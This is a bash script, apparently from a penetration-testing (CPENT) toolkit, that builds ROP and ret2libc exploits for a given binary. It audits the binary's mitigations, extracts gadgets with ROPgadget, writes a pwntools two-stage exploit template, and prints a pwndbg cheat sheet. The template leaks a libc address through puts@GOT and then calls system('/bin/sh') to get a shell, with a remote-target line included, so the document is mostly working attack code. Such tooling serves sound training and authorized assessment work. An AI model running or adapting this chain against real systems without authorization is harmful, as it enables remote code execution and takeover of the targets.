#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - ROP Chain & Ret2libc Exploit Builder
#
# Usage:
#   ./rop_builder.sh <BINARY_PATH> [ARCH] [OUTPUT_DIR]
#
# Examples:
#   ./rop_builder.sh ./vuln_elf x64
#   ./rop_builder.sh ./target_binary x86 ./rop_out
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

BINARY="${1:-}"
ARCH="${2:-x64}"
OUT="${3:-/tmp/rop_$(date +%s)}"

if [[ -z "$BINARY" ]]; then
    echo "Usage: $0 <BINARY_PATH> [x86|x64] [OUTPUT_DIR]"
    echo "  Example: $0 ./vuln_binary x64"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║          ROP CHAIN & RET2LIBC EXPLOIT BUILDER            ║"
echo "║     x86 / x64 Gadgets | Security Checks | PWN Templates  ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Binary   : $BINARY"
echo "Arch     : $ARCH"
echo "Output   : $OUT"
echo

# ─────────────────────────────────────────────
# 1. Binary Security Mitigation Audit (checksec)
# ─────────────────────────────────────────────
label "1. BINARY SECURITY MITIGATION AUDIT"

if command -v checksec >/dev/null 2>&1; then
    checksec --file="$BINARY" | tee "$OUT/checksec.txt"
else
    info "Running readelf security header check..."
    readelf -l "$BINARY" 2>/dev/null | grep -i "GNU_STACK" && echo "  NX/DEP: Check if stack is RWX or RW"
fi
echo

# ─────────────────────────────────────────────
# 2. Automated Gadget Harvesting (ROPgadget)
# ─────────────────────────────────────────────
label "2. GADGET EXTRACTION (ROPGADGET)"

if command -v ROPgadget >/dev/null 2>&1 && [[ -f "$BINARY" ]]; then
    info "Extracting ROP gadgets to $OUT/gadgets.txt..."
    ROPgadget --binary "$BINARY" > "$OUT/gadgets.txt" 2>/dev/null
    
    ok "Harvested $(wc -l < "$OUT/gadgets.txt") gadgets."
    echo
    info "Key x64 Parameter Passing Gadgets:"
    grep -E 'pop rdi ; ret|pop rsi ; ret|pop rdx ; ret|ret$' "$OUT/gadgets.txt" | head -n 10
else
    warn "ROPgadget not installed or binary not accessible."
    echo "  Install: pip3 install ROPgadget"
fi
echo

# ─────────────────────────────────────────────
# 3. Ret2libc & Pwntools Exploit Python Template
# ─────────────────────────────────────────────
label "3. RET2LIBC EXPLOIT TEMPLATE GENERATION (x64 / Pwntools)"

TEMPLATE_FILE="$OUT/exploit_template.py"

cat << 'PWNPY' > "$TEMPLATE_FILE"
#!/usr/bin/env python3
# CPENT / Binary Exploit Template (ret2libc / ROP)
from pwn import *

# Target Configuration
binary_path = "./vuln"
context.binary = binary_path
context.terminal = ["tmux", "splitw", "-h"]
context.log_level = "info"

elf = ELF(binary_path, checksec=False)
# libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")  # Local libc or target remote libc

# Local execution vs Remote Target
p = process(binary_path)
# p = remote("10.10.10.10", 1337)

# Step 1: Buffer Offset
OFFSET = 40  # Update with pattern_offset result

# Step 2: Essential Gadgets (from ROPgadget)
# POP_RDI = 0x000000000040120b  # pop rdi; ret
# RET     = 0x000000000040101a  # ret (for 16-byte stack alignment)

# Step 3: Leak libc address via puts(puts@got)
# payload1  = b"A" * OFFSET
# payload1 += p64(POP_RDI)
# payload1 += p64(elf.got['puts'])
# payload1 += p64(elf.plt['puts'])
# payload1 += p64(elf.symbols['main'])  # Return to main for second stage

# p.sendline(payload1)
# leaked_puts = u64(p.recvline().strip().ljust(8, b"\x00"))
# libc.address = leaked_puts - libc.symbols['puts']
# info(f"Leaked puts: {hex(leaked_puts)}")
# info(f"Calculated libc base: {hex(libc.address)}")

# Step 4: System("/bin/sh") Stage 2 Payload
# payload2  = b"A" * OFFSET
# payload2 += p64(RET)  # Stack alignment
# payload2 += p64(POP_RDI)
# payload2 += p64(next(libc.search(b"/bin/sh\x00")))
# payload2 += p64(libc.symbols['system'])

# p.sendline(payload2)
# p.interactive()
PWNPY

ok "Pwntools Ret2libc exploit template generated → $TEMPLATE_FILE"
echo

# ─────────────────────────────────────────────
# 4. GDB Cheatsheet for Exploitation
# ─────────────────────────────────────────────
label "4. GDB / PWNDBG DEBUGGING CHEATSHEET"
cat << 'GDBREF'
  [1] Generate and find pattern offset:
    gdb-pwndbg ./vuln
    pwndbg> cyclic 100
    pwndbg> run < input.txt
    pwndbg> cyclic -l $rsp  (or $eip for 32-bit)

  [2] Find system & /bin/sh inside GDB:
    pwndbg> p system
    pwndbg> search "/bin/sh"
    pwndbg> vmmap  (check ASLR and memory mappings)

  [3] Check stack alignment on Ubuntu 18.04+ (SIGSEGV in do_system movaps):
    # Fix: insert extra 'ret;' gadget before system() call!
GDBREF

echo
ok "ROP builder analysis complete."
